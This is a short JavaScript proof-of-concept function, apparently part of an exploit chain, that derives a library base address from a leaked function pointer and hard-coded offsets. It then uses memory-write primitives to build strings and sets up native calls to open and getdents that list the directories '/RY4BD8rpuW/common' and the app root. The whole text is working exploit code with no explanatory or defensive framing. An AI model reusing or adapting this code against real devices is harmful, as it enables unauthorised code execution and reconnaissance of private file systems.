// List /RY4BD8rpuW/common (fd 5) and /RY4BD8rpuW (fd 8).
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };
  const d0 = malloc(0x1000), d1 = malloc(0x1000);
  const open = S(0x1bed0), getdents = S(0x1d550);
  const windows = (tag, addr) => {
    const out = [];
    for (let i = 0; i < 12; i++) out.push({ tag: tag + '_' + i, addr: addr + i * 64, length: 64 });
    return out;
  };
  globalThis.PROBE_OUTPUTS = [
    ...windows('common', d0),
    ...windows('approot', d1),
  ];
  return [
    { address: open, args: [str('/RY4BD8rpuW/common'), 0, 0], tag: 'o_common' },
    { address: getdents, args: [5, d0, 0x1000], tag: 'gd_common' },
    { address: open, args: [str('/RY4BD8rpuW'), 0, 0], tag: 'o_approot' },
    { address: getdents, args: [8, d1, 0x1000], tag: 'gd_approot' },
  ];
}
